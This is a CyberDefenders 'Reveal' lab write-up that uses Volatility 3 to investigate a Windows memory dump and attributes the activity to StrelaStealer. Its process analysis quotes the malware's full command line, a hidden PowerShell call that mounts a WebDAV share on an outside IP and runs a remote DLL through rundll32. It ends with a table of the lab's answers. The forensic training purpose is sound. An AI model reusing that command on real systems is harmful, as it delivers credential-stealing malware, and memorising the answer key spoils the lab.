# Reveal – Windows Memory Forensics

**Platform:** CyberDefenders
**Category:** Endpoint Forensics
**Difficulty:** As listed on CyberDefenders
**Tool:** Volatility 3
**Focus:** Process Investigation, Memory Forensics, Threat Intelligence, Malware Analysis

---

## Scenario

A financial institution's SIEM flagged unusual activity on a workstation that had access to sensitive financial data. A memory dump was provided to investigate the suspected compromise.

The objective was to identify the malicious process, trace its parent process, investigate the command line, identify the remote shared directory, and correlate the indicators with threat intelligence to determine the malware family.

## 1. Identify the Memory Image

I started by navigating to the directory containing the extracted memory dump.

```bash
cd ~/Downloads/temp_extract_dir
ls -lh
```

The memory dump used for this investigation was:

```text
192-Reveal.dmp
```

I used Volatility 3 to inspect the memory image.

```bash
vol -f 192-Reveal.dmp windows.info
```

## 2. Identify the Suspicious Process

I started by examining the process tree to identify suspicious processes and understand their parent-child relationships.

```bash
vol -f 192-Reveal.dmp windows.pstree
```

To narrow down the investigation, I searched for PID `3692`.

```bash
vol -f 192-Reveal.dmp windows.pstree | grep "3692"
```

The output revealed:

```text
3692    4120    powershell.exe
```

The process was running with the following command line:

```powershell
powershell.exe -windowstyle hidden net use \\45.9.74.32@8888\davwwwroot\ ; rundll32 \\45.9.74.32@8888\davwwwroot\3435.dll,entry
```

**Observation:**

- `powershell.exe` was launched with the `-windowstyle hidden` option.
- Its PID was `3692`.
- Its parent PID was `4120`.
- The command line contained a remote network share and a second-stage DLL execution instruction.

This indicated suspicious PowerShell activity.

**Finding:**

- Malicious process: `powershell.exe`
- Parent PID: `4120`

## 3. Analyze the Command Line

The command line contained two important operations.

### Stage 1: Access the Remote Share

```cmd
net use \\45.9.74.32@8888\davwwwroot\
```

I observed that the process attempted to access a remote WebDAV resource.

Important details:

- Remote IP: `45.9.74.32`
- Port: `8888`
- Shared directory: `davwwwroot`

### Stage 2: Execute the Second-Stage Payload

```cmd
rundll32 \\45.9.74.32@8888\davwwwroot\3435.dll,entry
```

The command indicated that the Windows utility `rundll32.exe` was instructed to execute the DLL payload `3435.dll` using its `entry` export.

**Finding:**

- Second-stage payload: `3435.dll`
- Shared directory: `davwwwroot`
- Execution utility: `rundll32.exe`

## 4. Investigate the Process Hierarchy

I examined the parent process and its surrounding process tree.

```bash
vol -f 192-Reveal.dmp windows.pstree | grep -B 5 -A 5 "4120"
```

The output showed:

```text
9112    4120    wordpad.exe
3692    4120    powershell.exe
* 2416  3692    net.exe
* 6892  3692    conhost.exe
```

This revealed that both WordPad and PowerShell referenced PID `4120` as their parent.

I then checked the active process list.

```bash
vol -f 192-Reveal.dmp windows.pslist | grep 4120
```

PID `4120` did not appear as an active process, although child processes referenced it.

This was an interesting process artifact worth further investigation.

## 5. Analyze Network Connections

I used the Volatility network scanning plugin to identify network connections present in memory.

```bash
vol -f 192-Reveal.dmp windows.netscan
```

I identified the following connection:

```text
TCPv4
192.168.19.150:51038
45.9.74.32:8888
ESTABLISHED
PID: 2416
Process: net.exe
```

**Observation:**

The compromised workstation established a TCP connection to `45.9.74.32` on port `8888`.

This matched the remote IP and port found in the suspicious PowerShell command line.

The network artifact provided additional evidence supporting the remote WebDAV access.

## 6. Identify the Compromised User

To identify the account under which PowerShell was running, I used the `getsids` plugin.

```bash
vol -f 192-Reveal.dmp windows.getsids --pid 3692
```

The output contained:

```text
S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
```

I also checked the process environment variables.

```bash
vol -f 192-Reveal.dmp windows.envars --pid 3692
```

Relevant entries:

```text
USERNAME        Elon
USERPROFILE     C:\Users\Elon
HOMEPATH        \Users\Elon
```

The SID information and environment variables both identified the account as Elon.

I also noticed that the process had the Administrators group SID and a High Mandatory Level integrity label.

**Finding:**

- Compromised username: `Elon`

## 7. Investigate Suspicious Environment Variables

While inspecting the environment variables, I noticed several unusual variables with randomized names beginning with `ehaax`.

To isolate them, I saved the output and filtered the entries.

```bash
vol -f 192-Reveal.dmp windows.envars --pid 3692 > envars.txt
```

```bash
grep "ehaax" envars.txt
```

The variables contained individual characters as their values.

Reconstructing the values in the order returned by Volatility produced:

```text
uyqaelxdr1fs76ibvj8k9t5g4nm20wzop3hc
```

The sequence contained 36 unique characters.

These unusual variables appeared deliberately constructed and could represent an obfuscation-related artifact. However, their exact purpose was not established during this investigation.

## 8. Threat Intelligence Investigation

I investigated the suspicious IP address using VirusTotal.

**Indicator:**

```text
45.9.74.32
```

The VirusTotal results showed:

```text
14 / 91 security vendors and sandbox environments
```

flagging the IP address as malicious.

Further threat intelligence correlation associated the activity with the **StrelaStealer** malware family.

### Malware Overview – StrelaStealer

StrelaStealer is an information-stealing malware family primarily associated with targeting email credentials.

Its activities include:

- Targeting credentials stored by popular email clients.
- Extracting email account login information.
- Communicating with attacker-controlled infrastructure.
- Exfiltrating stolen information.

The presence of Mozilla Thunderbird on the workstation was relevant investigative context, although its presence alone does not prove that credentials were stolen.

**Finding:**

- Malware family: `StrelaStealer`

## 9. MITRE ATT&CK Mapping

The suspicious command line indicated the use of a legitimate Windows utility to execute a DLL payload.

| Technique  | MITRE ATT&CK ID | Evidence                                 |
| ---------- | --------------- | ---------------------------------------- |
| PowerShell | T1059.001       | Hidden PowerShell execution              |
| Rundll32   | T1218.011       | Execution of `3435.dll` through Rundll32 |

The answer required for the second-stage execution sub-technique was:

```text
T1218.011
```

**Technique name:** System Binary Proxy Execution: Rundll32.

## 10. Attack Reconstruction

Based on the collected artifacts, I reconstructed the suspected attack flow:

1. PowerShell was launched under the compromised account `Elon`.
2. PowerShell executed with a hidden window.
3. The command invoked `net use` to access a remote WebDAV resource.
4. The workstation connected to `45.9.74.32` on port `8888`.
5. The remote directory was identified as `davwwwroot`.
6. The command instructed `rundll32.exe` to execute `3435.dll` using the `entry` export.
7. Threat intelligence correlated the activity with StrelaStealer.

The memory artifacts establish the suspicious execution command and network connection. Successful DLL execution and credential exfiltration were not independently confirmed.

## 11. Final Answers

| Question                       | Answer           |
| ------------------------------ | ---------------- |
| Q1. Malicious process          | `powershell.exe` |
| Q2. Parent PID                 | `4120`           |
| Q3. Second-stage payload       | `3435.dll`       |
| Q4. Remote shared directory    | `davwwwroot`     |
| Q5. MITRE ATT&CK sub-technique | `T1218.011`      |
| Q6. Username                   | `Elon`           |
| Q7. Malware family             | `StrelaStealer`  |

## 12. Lessons Learned

Through this investigation, I learned how to:

- Analyze Windows memory dumps using Volatility 3.
- Investigate process relationships using `pstree` and `pslist`.
- Identify suspicious command-line arguments using process artifacts.
- Investigate network connections using `netscan`.
- Extract user and security information using `getsids` and `envars`.
- Identify suspicious environment variables.
- Correlate network indicators with VirusTotal.
- Map suspicious execution behavior to MITRE ATT&CK.
- Reconstruct a multi-stage attack using endpoint forensic evidence.

---

**Challenge:** Reveal Lab
**Platform:** CyberDefenders
**Primary Tool:** Volatility 3
**Malware Attribution:** StrelaStealer
**Status:** Investigation completed
